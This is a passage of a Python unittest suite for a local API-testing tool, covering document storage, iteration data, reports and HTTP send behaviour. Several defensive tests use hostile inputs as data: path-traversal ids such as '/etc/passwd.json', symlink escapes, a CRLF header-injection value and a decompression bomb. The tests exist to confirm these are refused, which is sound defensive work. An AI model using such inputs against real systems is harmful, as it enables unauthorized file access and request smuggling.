        self.assertEqual(self.call("GET", "/api/environments/Local.json")[0], 404)  # bare = environments/Local.json
        self.assertEqual(self.listing("collections"), [])

    def test_legacy_ids_still_work(self):
        self.write("Orders.json", self.coll("Orders"))
        self.write("environments/Staging.json", self.env("Staging"))
        self.assertEqual(self.call("PUT", "/api/collections/Orders.json", self.coll("Orders 2"))[0], 200)
        self.assertEqual(self.call("GET", "/api/collections/Orders.json")[1]["info"]["name"], "Orders 2")
        self.assertEqual(self.call("PUT", "/api/environments/Staging.json", self.env("Staging 2"))[0], 200)
        self.assertEqual(json.loads((self.root / "environments" / "Staging.json").read_text())["name"], "Staging 2")
        self.assertEqual(self.call("POST", "/api/environments", {"document": self.env("Prod")})[1]["id"], "Prod.json")
        self.assertEqual(self.call("POST", "/api/collections", {"collection": self.coll("New")})[1]["id"], "New.json")
        self.assertEqual(self.call("DELETE", "/api/collections/Orders.json")[0], 200)
        self.assertEqual(self.call("DELETE", "/api/environments/Staging.json")[0], 200)
        self.assertFalse((self.root / "Orders.json").exists() or (self.root / "environments" / "Staging.json").exists())

    def test_create_in_a_folder_creates_the_folder(self):
        status, res = self.call("POST", "/api/collections", {"collection": self.coll("Orders"), "folder": "teams/alpha"})
        self.assertEqual((status, res["id"]), (201, "teams/alpha/Orders.json"))
        p = self.root / "teams" / "alpha" / "Orders.json"
        if os.name != "nt":  # Windows has no Unix file modes
            self.assertEqual(p.stat().st_mode & 0o777, 0o600)
        self.assertEqual(self.call("POST", "/api/collections", {"collection": self.coll("orders"), "folder": "teams/alpha"})[1]["id"],
                         "teams/alpha/orders-2.json")                                         # case-insensitive per folder
        self.assertEqual(self.call("POST", "/api/collections", {"collection": self.coll("Orders")})[1]["id"], "Orders.json")
        self.assertIn(("teams/alpha", "teams/alpha/Orders.json", "Orders"), self.listing("collections"))
        env = lambda folder, name="Staging": self.call("POST", "/api/environments", {"document": self.env(name), "folder": folder})
        self.assertEqual(env("payments")[1]["id"], "payments/Staging.json")
        self.assertEqual(env("")[1]["id"], "Staging.json")
        self.assertEqual(env("environments/team")[1]["id"], "environments/team/Staging.json")
        self.assertEqual(env("payments", "Globals")[1]["id"], "payments/globals-env.json")
        for bad in ("../x", ".hidden", "a/../b", "a//b", "a\\b", "/".join("abcdefghi"), 5):
            self.assertEqual(env(bad)[0], 400, bad)
        self.assertEqual(self.call("POST", "/api/collections", {"collection": self.coll("X"), "folder": "Teams"})[0], 400)  # "teams" exists
        self.assertFalse((self.root.parent / "x").exists())
        self.assertEqual(list(self.root.rglob("*.tmp")), [])

    def test_invalid_ids_are_rejected(self):
        self.write("ok/Fine.json", self.coll("Fine"))
        bad = ["../secret.json", "ok/../Fine.json", "/etc/passwd.json", "./Fine.json", "ok/./Fine.json", ".apiman/state.json",
               "ok/.git/x.json", "ok//Fine.json", "ok\\Fine.json", "/".join("abcdefghi") + "/x.json", "ok/Fine.json\n", "ok/Fine.txt"]
        for doc_id in bad:
            for method in ("GET", "PUT", "DELETE"):
                status = self.call(method, "/api/collections/" + self.q(doc_id), self.coll("x") if method == "PUT" else None)[0]
                self.assertIn(status, (400, 404), (method, doc_id))
        for doc_id in ("../secret.json", "./../secret.json", "environments/../x.json", ".apiman/state.json"):
            self.assertEqual(self.call("GET", "/api/environments/" + self.q(doc_id))[0], 400, doc_id)
        self.assertEqual(self.call("PUT", "/api/environments/" + self.q("./../x.json"), self.env("x"))[0], 400)
        self.assertFalse((self.root.parent / "x.json").exists())
        # a file where a folder should be: a clear 400, not a dropped connection
        self.assertEqual(self.call("PUT", "/api/collections/" + self.q("ok/Fine.json/x.json"), self.coll("x"))[0], 400)
        self.assertEqual(self.call("POST", "/api/collections", {"collection": self.coll("X"), "folder": "ok/Fine.json"})[0], 400)
        self.assertEqual(self.call("PUT", "/api/collections/" + self.q("missing/x.json"), self.coll("x"))[0], 404)

    def test_symlinks_never_lead_out_of_the_data_folder(self):
        out = Path(self.outside.name)
        self.write("Secret.json", self.coll("Secret"), base=out)
        os.symlink(out, self.root / "linked")                          # symlinked folder: skipped
        os.symlink(out / "Secret.json", self.root / "Link.json")       # symlinked file pointing outside
        self.write("real/Inner.json", self.coll("Inner"))
        os.symlink(self.root / "real", self.root / "alias")            # even a link inside the data folder
        self.assertEqual([i for _, i, _ in self.listing("collections")], ["real/Inner.json"])
        for doc_id in ("linked/Secret.json", "Link.json", "alias/Inner.json"):
            self.assertEqual(self.call("GET", "/api/collections/" + self.q(doc_id))[0], 400, doc_id)
            self.assertEqual(self.call("PUT", "/api/collections/" + self.q(doc_id), self.coll("pwned"))[0], 400, doc_id)
        self.assertEqual(self.call("POST", "/api/collections", {"collection": self.coll("X"), "folder": "linked"})[0], 400)
        self.assertEqual(json.loads((out / "Secret.json").read_text())["info"]["name"], "Secret")
        self.assertEqual(os.listdir(out), ["Secret.json"])

    def test_hidden_folders_and_node_modules_are_never_listed(self):
        for rel in (".apiman/Hidden.json", ".git/Hidden.json", "node_modules/pkg/Hidden.json", "a/.cache/Hidden.json", ".Hidden.json"):
            self.write(rel, self.coll("Hidden"))
            self.write(rel.replace("Hidden.json", "HiddenEnv.json"), self.env("Hidden"))
        self.assertEqual(self.listing("collections"), [])
        self.assertEqual(self.listing("environments"), [])
        self.assertEqual(self.call("PUT", "/api/collections/" + self.q(".apiman/state.json"), self.coll("x"))[0], 400)
        self.assertEqual(self.call("POST", "/api/collections", {"collection": self.coll("X"), "folder": ".apiman"})[0], 400)

    def test_put_on_a_nested_id_writes_in_place(self):
        p = self.write("payments/v2/Orders.postman_collection.json", self.coll("Orders"))
        os.chmod(p, 0o640)
        cid = self.q("payments/v2/Orders.postman_collection.json")
        req = urllib.request.Request(f"{self.base}/api/collections/{cid}", headers={config.TOKEN_HEADER: http_handler.SESSION_TOKEN})
        with urllib.request.urlopen(req) as r:
            version = r.headers["X-Version"]
        renamed = {"info": {"name": "Orders (renamed)"}, "item": [{"name": "r"}]}
        self.assertEqual(self.call("PUT", f"/api/collections/{cid}", renamed, headers={"If-Match": version})[0], 200)
        self.assertEqual(json.loads(p.read_text())["info"]["name"], "Orders (renamed)")
        if os.name != "nt":  # Windows has no Unix file modes
            self.assertEqual(p.stat().st_mode & 0o777, 0o640)
        self.assertEqual(sorted(x.relative_to(self.root).as_posix() for x in self.root.rglob("*") if x.is_file()),
                         ["payments/v2/Orders.postman_collection.json"])
        self.assertEqual(self.call("PUT", f"/api/collections/{cid}", self.coll("stale"), headers={"If-Match": version})[0], 409)
        self.assertEqual(self.call("DELETE", f"/api/collections/{cid}", headers={"If-Match": version})[0], 409)
        self.assertEqual(self.listing("collections"), [("payments/v2", "payments/v2/Orders.postman_collection.json", "Orders (renamed)")])
        self.assertEqual(self.call("PUT", "/api/collections/" + self.q("payments/v2/orders.postman_collection.json"), self.coll("x"))[0], 400)

    def test_listing_follows_changes_and_stops_at_the_file_limit(self):
        p = self.write("A.json", self.coll("First"))
        self.assertEqual(self.listing("collections"), [("", "A.json", "First")])
        p.write_text(json.dumps(self.coll("Second name")), "utf-8")      # the cache notices the change (size/mtime)
        self.assertEqual(self.listing("collections"), [("", "A.json", "Second name")])
        p.write_text(json.dumps(self.env("Now an env")), "utf-8")
        self.assertEqual(self.listing("collections"), [])
        for i in range(5):
            self.write(f"many/C{i}.json", self.coll(f"C{i}"))
        old = stores.MAX_SCAN_FILES
        stores.MAX_SCAN_FILES = 3
        try:
            self.assertEqual(len(self.listing("collections")), 2)            # A.json counts too; the rest is still listed
        finally:
            stores.MAX_SCAN_FILES = old
        big = self.write("Big.json", json.dumps(self.coll("Big")))
        old = stores.MAX_SCAN_FILE
        stores.MAX_SCAN_FILE = big.stat().st_size - 1
        try:
            self.assertNotIn("Big.json", [i for _, i, _ in self.listing("collections")])
        finally:
            stores.MAX_SCAN_FILE = old

    def test_run_finds_documents_by_id_or_name_in_nested_folders(self):
        self.write("payments/v2/Orders.postman_collection.json", self.coll("Orders API"))
        self.write("environments/team/Staging.json", self.env("Staging"))
        self.write("environments/globals.json", self.env("Globals"))
        data = str(self.root)
        target = str(self.root / "payments" / "v2" / "Orders.postman_collection.json")
        self.assertEqual(headless_run.resolve_run_file("payments/v2/Orders.postman_collection.json", "collections", data), target)
        self.assertEqual(headless_run.resolve_run_file("orders api", "collections", data), target)
        self.assertEqual(headless_run.resolve_run_file("Staging", "environments", data), str(self.root / "environments" / "team" / "Staging.json"))
        self.assertEqual(headless_run.resolve_run_file("globals.json", "environments", data), str(self.root / "environments" / "globals.json"))
        self.assertEqual(headless_run.resolve_run_file("Nope", "collections", data), "Nope")  # reported as a missing file later
        self.write("other/Orders.json", self.coll("Orders API"))
        with self.assertRaises(SystemExit):
            headless_run.resolve_run_file("Orders API", "collections", data)            # ambiguous name: refused, not guessed


class RunDataAndReportsTest(unittest.TestCase):
    """`server.py run`: iteration data (-d), the RUN_JOB seam, the report event and the reports, without a browser."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.dir = Path(self.tmp.name)

    def tearDown(self):
        self.tmp.cleanup()

    def file(self, name, content):
        p = self.dir / name
        p.write_bytes(content if isinstance(content, bytes) else content.encode("utf-8"))
        return str(p)

    def refused(self, name, content, *words):
        with self.assertRaises(SystemExit) as cm:
            headless_run.load_iteration_data(self.file(name, content))
        msg = str(cm.exception.code)
        self.assertTrue(msg.startswith("error: "), msg)
        for w in words:
            self.assertIn(w, msg)
        return msg

    @staticmethod
    def args(argv):
        return headless_run.run_parser().parse_args(argv)

    # ---------- CSV ----------

    def test_csv_quotes_embedded_commas_newlines_and_bom(self):
        text = '﻿id,name , note\r\n1,"Smith, Jane","line one\nline two"\r\n2,"say ""hi""",\r\n\r\n'
        rows = headless_run.load_iteration_data(self.file("rows.csv", text.encode("utf-8")))
        self.assertEqual(rows, [{"id": "1", "name": "Smith, Jane", "note": "line one\nline two"},
                                {"id": "2", "name": 'say "hi"', "note": ""}])
        self.assertEqual(list(rows[0]), ["id", "name", "note"])               # BOM gone, header names trimmed
        self.assertEqual(headless_run.load_iteration_data(self.file("unix.csv", "a\nx\ny")), [{"a": "x"}, {"a": "y"}])  # no final newline
        self.assertEqual(headless_run.load_iteration_data(self.file("data.txt", "a,b\n1,2\n")), [{"a": "1", "b": "2"}])  # unknown extension: CSV

    def test_csv_mistakes_are_refused_clearly(self):
        self.refused("ragged.csv", "a,b\n1,2\n3\n", "row 2", "line 3", "1 value", "2 columns")
        self.refused("long.csv", "a,b\n1,2,3\n", "row 1", "3 values")
        self.refused("empty.csv", "", "empty")
        self.refused("blank.csv", "\n\n  \n", "empty")
        self.refused("header.csv", "a,b\n", "no data rows", "header")
        self.refused("noname.csv", "a,,c\n1,2,3\n", "column 2", "no name")
        self.refused("dup.csv", "a,b,a\n1,2,3\n", '"a" twice')
        self.refused("badquote.csv", 'a,b\n"1"x,2\n', "isn't valid CSV")
        self.refused("latin1.csv", "name\nCaf\xe9\n".encode("latin-1"), "UTF-8")
        with self.assertRaises(SystemExit) as cm:
            headless_run.load_iteration_data(str(self.dir / "nope.csv"))
        self.assertIn("not found", str(cm.exception.code))

    def test_limits_rows_and_size(self):
        old_rows, old_size = headless_run.MAX_DATA_ROWS, headless_run.MAX_ITERATION_FILE
        headless_run.MAX_DATA_ROWS = 3
        try:
            self.assertEqual(len(headless_run.load_iteration_data(self.file("ok.csv", "a\n1\n2\n3\n"))), 3)
            self.refused("many.csv", "a\n1\n2\n3\n4\n", "more than 3 rows")
            self.refused("many.json", "[{}, {}, {}, {}]", "4 rows", "limit is 3")
        finally:
            headless_run.MAX_DATA_ROWS = old_rows
        self.assertEqual(headless_run.MAX_DATA_ROWS, 100_000)
        self.assertEqual(headless_run.MAX_ITERATION_FILE, 20 * 1024 * 1024)
        headless_run.MAX_ITERATION_FILE = 10
        try:
            self.refused("big.csv", "a\n1234567890\n", "too large")
        finally:
            headless_run.MAX_ITERATION_FILE = old_size

    # ---------- JSON ----------

    def test_json_rows_become_strings_like_postman(self):
        rows = headless_run.load_iteration_data(self.file("rows.json", '﻿[{"id": 1, "price": 2.5, "ok": true, "none": null, "name": "Zoë"}, {"id": 2}]'))
        self.assertEqual(rows, [{"id": "1", "price": "2.5", "ok": "true", "none": "", "name": "Zoë"}, {"id": "2"}])
        self.assertEqual(headless_run.load_iteration_data(self.file("data", ' [{"a": "x"}]')), [{"a": "x"}])  # sniffed by its "["

    def test_json_that_isnt_an_array_of_flat_objects_is_refused(self):
        self.refused("obj.json", '{"id": 1}', "array of objects")
        self.refused("scalars.json", "[1, 2]", "row 1", "isn't an object")
        self.refused("nested.json", '[{"id": 1}, {"user": {"id": 2}}]', "row 2", '"user"', "nested")
        self.refused("list.json", '[{"ids": [1, 2]}]', "row 1", "nested")
        self.refused("empty.json", "[]", "no data rows")
        self.refused("blank.json", "   ", "empty")
        self.refused("broken.json", "[{", "isn't valid JSON")

    # ---------- iterations and the RUN_JOB seam ----------

    def test_iterations_follow_the_data_and_n_caps_them(self):
        rows = [{"a": str(i)} for i in range(5)]
        self.assertEqual(headless_run.run_iterations(None, None), 1)
        self.assertEqual(headless_run.run_iterations(3, None), 3)
        self.assertEqual(headless_run.run_iterations(None, rows), 5)       # data, no -n: one per row
        self.assertEqual(headless_run.run_iterations(2, rows), 2)          # -n caps it
        self.assertEqual(headless_run.run_iterations(9, rows), 5)          # ...but never past the rows

    def test_run_job_carries_data_and_report_options(self):
        rows = [{"id": "1"}, {"id": "2"}, {"id": "3"}]
        a = self.args(["c.json", "-d", "rows.csv", "--html", "r.html", "--report-bodies", "--folder", "Smoke", "--delay", "5", "--bail"])
        self.assertEqual(a.iteration_data, "rows.csv")
        self.assertIsNone(a.iterations)
        self.assertEqual(headless_run.build_run_job(a, True, rows), {
            "cid": "collection.json", "envId": "env.json", "folder": "Smoke", "iterations": 3, "delay": 5, "bail": True,
            "iterationData": rows, "dataFile": "rows.csv", "report": {"html": True, "bodies": True}})
        job = headless_run.build_run_job(self.args(["c.json", "--iteration-data", "x.json", "-n", "2"]), False, rows)
        self.assertEqual((job["envId"], job["iterations"], job["iterationData"]), ("", 2, rows[:2]))
        self.assertEqual(job["report"], {"html": False, "bodies": False})
        job = headless_run.build_run_job(self.args(["c.json", "-n", "4", "--report-bodies"]), False, None)
        self.assertEqual((job["iterations"], job["iterationData"], job["report"]), (4, None, {"html": False, "bodies": False}))
        json.dumps(job)  # served as-is in /api/info

    def test_bad_data_fails_before_a_browser_is_looked_for(self):
        old = headless_run.find_browser
        headless_run.find_browser = lambda *a: self.fail("looked for a browser")
        try:
            with self.assertRaises(SystemExit) as cm:
                headless_run.run_main(["c.json", "-d", self.file("bad.csv", "a,b\n1\n")])
            self.assertIn("row 1", str(cm.exception.code))
            with self.assertRaises(SystemExit) as cm:
                headless_run.run_main(["c.json", "-n", "0"])
            self.assertIn("1 or more", str(cm.exception.code))
        finally:
            headless_run.find_browser = old

    # ---------- run events, the HTML report and the reports ----------

    @staticmethod
    def result(it, row, passed=True, error=""):
        return {"iteration": it, "dataRow": row, "name": "Get order", "path": ["Orders"], "method": "GET", "url": "https://api.test/o/1",
                "status": None if error else 200, "reason": "" if error else "OK", "timeMs": None if error else 12, "size": 10,
                "error": error, "warnings": [], "logs": [], "tests": [{"name": "status is 200", "passed": passed, "error": "" if passed else "expected 500"}]}

    def queue_of(self, *events):
        q = queue.Queue()
        for e in events:
            q.put(e)
        return q

    def test_report_event_is_written_to_the_html_file(self):
        html = "<!doctype html><title>Run</title><p>Zoë ✓</p>"
        shown = []
        results, outcome, report = headless_run.consume_run_events(self.queue_of(
            {"type": "result", "result": self.result(1, 1)}, {"type": "report", "html": html}, {"type": "done", "totals": {}}),
            lambda: None, shown.append)
        self.assertEqual((len(results), len(shown), outcome, report), (1, 1, {"type": "done"}, html))
        out = self.dir / "report.html"
        self.assertIsNone(headless_run.write_html_report(report, str(out)))
        self.assertEqual(out.read_text("utf-8"), html)

    def test_no_report_means_no_file_and_a_warning(self):
        results, outcome, report = headless_run.consume_run_events(self.queue_of({"type": "fatal", "error": "No folder named x"}), lambda: None)
        self.assertEqual((results, outcome, report), ([], {"type": "fatal", "error": "No folder named x"}, None))
        out = self.dir / "report.html"
        self.assertIn("wasn't written", headless_run.write_html_report(report, str(out)))
        self.assertFalse(out.exists())
        old = config.MAX_REPORT
        config.MAX_REPORT = 10
        try:
            _, _, report = headless_run.consume_run_events(self.queue_of({"type": "report", "html": "<!doctype html>" + "x" * 20}, {"type": "done"}), lambda: None)
        finally:
            config.MAX_REPORT = old
        self.assertIn("larger than", headless_run.write_html_report(report, str(out)))
        self.assertFalse(out.exists())
        _, outcome, _ = headless_run.consume_run_events(queue.Queue(), lambda: "the browser exited unexpectedly (code 1).")
        self.assertEqual(outcome, {"type": "fatal", "error": "the browser exited unexpectedly (code 1)."})

    def test_results_without_iteration_fields_still_work(self):
        r = self.result(1, None)
        del r["iteration"], r["dataRow"]
        results, _, _ = headless_run.consume_run_events(self.queue_of({"type": "result", "result": r}, {"type": "done"}), lambda: None)
        self.assertEqual((results[0]["iteration"], results[0]["dataRow"]), (1, None))

    def test_junit_names_and_properties_carry_iteration_and_data_row(self):
        import xml.etree.ElementTree as ET
        path = self.dir / "junit.xml"
        headless_run.junit_report([self.result(1, 1), self.result(2, 2, passed=False), self.result(3, 3, error="connection refused")],
                            "Orders API", str(path), 3, True)
        root = ET.parse(path).getroot()
        self.assertEqual((root.get("tests"), root.get("failures"), root.get("errors")), ("4", "1", "1"))
        suites = root.findall("testsuite")
        self.assertEqual([s.get("name") for s in suites], ["Orders / Get order (iteration 1, data row 1)",
                                                           "Orders / Get order (iteration 2, data row 2)",
                                                           "Orders / Get order (iteration 3, data row 3)"])
        self.assertEqual({p.get("name"): p.get("value") for p in suites[1].find("properties")}, {"iteration": "2", "dataRow": "2"})
        self.assertEqual(suites[1].find("testcase").get("name"), "status is 200 [iteration 2, data row 2]")
        self.assertIsNotNone(suites[1].find("testcase/failure"))
        self.assertEqual(suites[2].find("testcase").get("name"), "GET request [iteration 3, data row 3]")
        # one plain iteration, no data: names stay as they were
        headless_run.junit_report([self.result(1, None)], "Orders API", str(path))
        suite = ET.parse(path).getroot().find("testsuite")
        self.assertEqual((suite.get("name"), suite.find("properties"), suite.find("testcase").get("name")),
                         ("Orders / Get order", None, "status is 200"))

    def test_skipped_request_is_reported_as_skipped(self):
        import xml.etree.ElementTree as ET
        path = self.dir / "junit-skip.xml"
        skipped = {**self.result(1, 1), "status": None, "reason": "", "timeMs": None, "tests": [], "skipped": True}
        headless_run.junit_report([skipped], "Orders API", str(path), 1, True)
        case = ET.parse(path).getroot().find("testsuite/testcase")
        self.assertEqual(case.get("name"), "GET skipped [iteration 1, data row 1]")
        self.assertIsNotNone(case.find("skipped"))

    def test_console_label(self):
        self.assertEqual(headless_run.iteration_label({"iteration": 1, "dataRow": None}, 1, False), "")
        self.assertEqual(headless_run.iteration_label({"iteration": 2, "dataRow": None}, 3, False), "iteration 2")
        self.assertEqual(headless_run.iteration_label({"iteration": 1, "dataRow": 1}, 1, True), "iteration 1, data row 1")

    # ---------- the run-event endpoint ----------

    def test_run_event_endpoint_only_during_a_run_and_with_the_token(self):
        handler = type("RunHandler", (http_handler.Handler,), {})
        handler.stores = stores.make_stores(self.tmp.name)
        srv = start(handler)
        base = f"http://127.0.0.1:{srv.server_address[1]}"

        def post(body, token=http_handler.SESSION_TOKEN):
            req = urllib.request.Request(base + "/api/run-event", method="POST", data=json.dumps(body).encode(),
                                         headers={config.TOKEN_HEADER: token} if token else {})
            try:
                with urllib.request.urlopen(req) as r:
                    return r.status
            except urllib.error.HTTPError as e:
                with e:
                    return e.code
        old, old_max = http_handler.RUN_EVENTS, http_handler.MAX_REQUEST
        try:
            http_handler.RUN_EVENTS = None
            self.assertEqual(post({"type": "report", "html": "<!doctype html>"}), 404)   # no run: no endpoint
            http_handler.RUN_EVENTS = queue.Queue()
            self.assertEqual(post({"type": "report", "html": "<!doctype html>"}, token=None), 403)
            self.assertEqual(post({"type": "report", "html": "<!doctype html>"}, token="wrong"), 403)
            self.assertEqual(post(["not", "an", "event"]), 400)
            self.assertTrue(http_handler.RUN_EVENTS.empty())
            http_handler.MAX_REQUEST = 1024 * 1024                                             # a report may exceed a plain request's limit
            big = "<!doctype html>" + "é" * (1024 * 1024)
            self.assertEqual(post({"type": "report", "html": big}), 200)
            self.assertEqual(http_handler.RUN_EVENTS.get_nowait()["html"], big)
        finally:
            http_handler.MAX_REQUEST = old_max
            http_handler.RUN_EVENTS = old
            srv.shutdown()
            srv.server_close()


class Wire(BaseHTTPRequestHandler):
    """A target API for the send() regressions: compression, redirects, cookies, and what arrived on the wire."""

    def answer(self, status=200, body=b"", headers=()):
        self.send_response(status)
        for k, v in headers:
            self.send_header(k, v)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(body)

    def handle_any(self):
        import gzip
        n = int(self.headers.get("Content-Length") or 0)
        got = self.rfile.read(n) if n else b""
        p = self.path
        echo = lambda: self.answer(200, json.dumps({"method": self.command, "path": p, "body": got.decode("utf-8", "replace"),
                                                     "auth": self.headers.get("Authorization"), "cookie": self.headers.get("Cookie"),
                                                     "ae": self.headers.get("Accept-Encoding")}).encode(), [("Content-Type", "application/json")])
        if p == "/gzip":
            return self.answer(200, gzip.compress(b'{"gz": true}'), [("Content-Encoding", "gzip")])
        if p == "/deflate":
            return self.answer(200, zlib.compress(b'{"deflate": true}'), [("Content-Encoding", "deflate")])
        if p == "/rawdeflate":
            c = zlib.compressobj(wbits=-15)
            return self.answer(200, c.compress(b'{"raw": true}') + c.flush(), [("Content-Encoding", "deflate")])
        if p == "/bomb":  # 25 MB of zeros in ~25 KB
            return self.answer(200, gzip.compress(b"0" * (25 * 1024 * 1024)), [("Content-Encoding", "gzip")])
        if p.startswith("/r307") or p.startswith("/r302"):
            return self.answer(int(p[2:5]), b"", [("Location", "/echo?after=1")])
        if p.startswith("/loop/"):
            return self.answer(302, b"", [("Location", f"/loop/{int(p[6:]) + 1}")])
        if p == "/setcookie":
            return self.answer(302, b"", [("Set-Cookie", "sid=abc; Path=/"), ("Location", "/echo")])
        if p.startswith("/to307?"):
            return self.answer(307, b"", [("Location", urllib.parse.unquote(p.split("=", 1)[1]))])
        if p.startswith("/to-other?"):
            return self.answer(302, b"", [("Location", urllib.parse.unquote(p.split("=", 1)[1]))])
        return echo()

    do_GET = do_POST = do_PUT = do_HEAD = handle_any

    def log_message(self, *a):
        pass


class SendRegressionTest(unittest.TestCase):
    """What the reviewer found in send(), kept fixed: one test per finding."""

    @classmethod
    def setUpClass(cls):
        cls.srv = start(Wire)
        cls.base = f"http://127.0.0.1:{cls.srv.server_address[1]}"
        cls.tmp = tempfile.TemporaryDirectory()

    @classmethod
    def tearDownClass(cls):
        cls.srv.shutdown()
        cls.tmp.cleanup()

    def send(self, url, method="GET", body=None, headers=(), **kw):
        return proxy.send({"method": method, "url": url, "body": body, "headers": [list(h) for h in headers], **kw}, self.tmp.name)

    def j(self, r):
        self.assertNotIn("error", r, r.get("error"))
        return json.loads(r["body"])

    def test_1_spaces_and_non_ascii_in_the_url_are_encoded(self):
        got = self.j(self.send(self.base + "/anything/ಕ path?q=hello world&lang=ಕನ್ನಡ&keep=%2F"))
        self.assertEqual(got["path"], "/anything/%E0%B2%95%20path?q=hello%20world&lang=%E0%B2%95%E0%B2%A8%E0%B3%8D%E0%B2%A8%E0%B2%A1&keep=%2F")
        self.assertEqual(proxy.encode_url("http://bücher.example/x")[0], "http://xn--bcher-kva.example/x")

    def test_2_compressed_responses_are_decoded(self):
        for path, want in (("/gzip", {"gz": True}), ("/deflate", {"deflate": True}), ("/rawdeflate", {"raw": True})):
            r = self.send(self.base + path)
            self.assertFalse(r["binary"], path)
            self.assertEqual(json.loads(r["body"]), want)
            self.assertIn(r["encoding"], ("gzip", "deflate"))
        self.assertIn("gzip", self.j(self.send(self.base + "/echo"))["ae"])        # asked for, like Postman
        bomb = self.send(self.base + "/bomb")                                     # capped while decoding
        self.assertTrue(bomb["truncated"])
        self.assertEqual(bomb["size"], proxy.MAX_RESPONSE)

    def test_3_redirects_keep_or_change_the_method_like_browsers(self):
        got = self.j(self.send(self.base + "/r307", "POST", '{"a":1}', [("Content-Type", "application/json")]))
        self.assertEqual((got["method"], got["body"]), ("POST", '{"a":1}'))       # 307: same method and body
        got = self.j(self.send(self.base + "/r302", "PUT", "x"))
        self.assertEqual((got["method"], got["body"]), ("GET", ""))               # 302: GET, no body
        head = self.send(self.base + "/r302", "HEAD")
        self.assertEqual(head["status"], 200)                                     # HEAD stays HEAD (no body to read)

    def test_3b_a_body_never_follows_a_307_to_another_site(self):
        other = start(Wire)
        try:
            target = urllib.parse.quote(f"http://localhost:{other.server_address[1]}/echo", safe="")
            r = self.send(self.base + "/to307?u=" + target, "POST", "password=hunter2")
            self.assertEqual(r["status"], 307)                                    # the redirect itself is the answer
            self.assertTrue(r["redirectBodyRefused"].endswith("/echo"))
        finally:
            other.shutdown()

    def test_5_user_and_password_in_the_url_become_basic_auth(self):
        got = self.j(self.send(self.base.replace("://", "://user:p%40ss@") + "/echo"))
        self.assertEqual(got["auth"], "Basic " + base64.b64encode(b"user:p@ss").decode())
        got = self.j(self.send(self.base.replace("://", "://u:p@") + "/echo", headers=[("Authorization", "Bearer t")]))
        self.assertEqual(got["auth"], "Bearer t")                                  # an explicit Authorization wins

    def test_6_cookies_are_kept_across_redirects_and_requests(self):
        proxy.CookieStore.delete(self.tmp.name)
        r = self.send(self.base + "/setcookie")
        self.assertEqual(self.j(r)["cookie"], "sid=abc")                          # inside the redirect chain
        self.assertEqual([c["name"] for c in r["cookies"]], ["sid"])             # pm.cookies
        self.assertEqual(self.j(self.send(self.base + "/echo"))["cookie"], "sid=abc")   # and on the next request
        self.assertIsNone(self.j(self.send(self.base + "/echo", cookies=False))["cookie"])  # the setting off: none
        self.assertTrue(os.path.exists(os.path.join(self.tmp.name, ".apiman", "cookies.txt")))
        proxy.CookieStore.set(self.tmp.name, {"domain": "127.0.0.1", "name": "extra", "value": "1"})
        self.assertIn("extra=1", self.j(self.send(self.base + "/echo"))["cookie"])
        proxy.CookieStore.delete(self.tmp.name, "127.0.0.1", "/", "sid")
        self.assertEqual([c["name"] for c in proxy.CookieStore.list(self.tmp.name)], ["extra"])
        proxy.CookieStore.delete(self.tmp.name)
        self.assertEqual(proxy.CookieStore.list(self.tmp.name), [])

    def test_7_too_many_redirects_are_reported(self):
        r = self.send(self.base + "/loop/0", maxRedirects=5)
        self.assertTrue(r["redirectLimitHit"])
        self.assertEqual((r["status"], r["redirectLimit"]), (302, 5))
        self.assertFalse(self.send(self.base + "/r302")["redirectLimitHit"])

    def test_11_a_line_break_in_a_header_is_explained(self):
        r = self.send(self.base + "/echo", headers=[("X-Crlf", "a\r\nX-Injected: yes")])
        self.assertEqual(r["error"], "Header 'X-Crlf' contains a line break: remove it to send the request.")
        self.assertIn("isn't valid", self.send(self.base + "/echo", headers=[("Bad Name", "1")])["error"])

    def test_13_stripped_headers_are_named_as_typed(self):
        other = start(Wire)
        try:
            target = urllib.parse.quote(f"http://localhost:{other.server_address[1]}/echo", safe="")
            r = self.send(self.base + "/to-other?u=" + target, headers=[("X-Keep", "1"), ("Authorization", "Bearer t")])
            self.assertEqual(sorted(r["redirectStripped"]), ["Authorization", "X-Keep"])
        finally:
            other.shutdown()


@unittest.skipIf(os.name == "nt", "the fake Robot is a script with a #! line")
class RunLifecycleTest(unittest.TestCase):
    """Start, a second run refused, Stop twice, cleanup, the finish race and shutdown, with a fake Robot."""

    def setUp(self):
        import sys
        self.tmp = tempfile.TemporaryDirectory()
        self.root = self.tmp.name
        os.makedirs(os.path.join(self.root, "proj"))
        with open(os.path.join(self.root, "proj", "t.robot"), "w") as f:
            f.write("*** Test Cases ***\nT\n    Log    hi\n")
        fake = os.path.join(self.root, "fake-robot")
        with open(fake, "w") as f:  # answers the version probe; a run sleeps FAKE_SLEEP seconds, then exits FAKE_EXIT
            f.write(f"#!{sys.executable}\nimport os, sys, time\n"
                    "if sys.argv[1:2] == ['-c']: print('7.0'); sys.exit(0)\n"
                    "time.sleep(float(os.environ.get('FAKE_SLEEP', '0'))); sys.exit(int(os.environ.get('FAKE_EXIT', '0')))\n")
        os.chmod(fake, 0o755)
        self.env = {k: os.environ.get(k) for k in ("APIMAN_ROBOT_PYTHON", "FAKE_SLEEP", "FAKE_EXIT")}
        os.environ["APIMAN_ROBOT_PYTHON"] = fake
        self.stores = stores.make_stores(self.root)
        quiet_runs()

    def tearDown(self):
        quiet_runs()  # its run has written its last meta.json before the folder goes
        for k, v in self.env.items():
            if v is None:
                os.environ.pop(k, None)
            else:
                os.environ[k] = v
        self.tmp.cleanup()

    def start(self, sleep, code=0):
        os.environ["FAKE_SLEEP"], os.environ["FAKE_EXIT"] = str(sleep), str(code)
        return robot_runner.robot_start(self.root, self.stores, {"project": "proj", "envId": ""})

    def wait(self, run_id, timeout=15):
        out = runs.robot_run_dir(self.root, run_id)
        end = time.time() + timeout
        while time.time() < end:
            meta = runs.read_meta(out)
            with runs.RUNS_LOCK:
                gone = run_id not in runs.RUNS
            if meta["status"] != "running" and gone:
                return meta
            time.sleep(0.05)
        self.fail("the run never finished")

    def test_start_refuse_stop_twice_and_clean_up(self):
        meta = self.start(30)
        self.assertEqual(meta["status"], "running")
        with runs.RUNS_LOCK:
            varfile = runs.VARFILES[meta["id"]]
        self.assertTrue(os.path.exists(varfile))
        with self.assertRaises(runs.RunBusy):                                   # one run at a time
            self.start(0)
        with self.assertRaises(runs.RunBusy):                                   # a collection run too
            collection_runs.collection_run_start(self.root, {"project": "proj"})
        self.assertTrue(runs.robot_stop(meta["id"]))
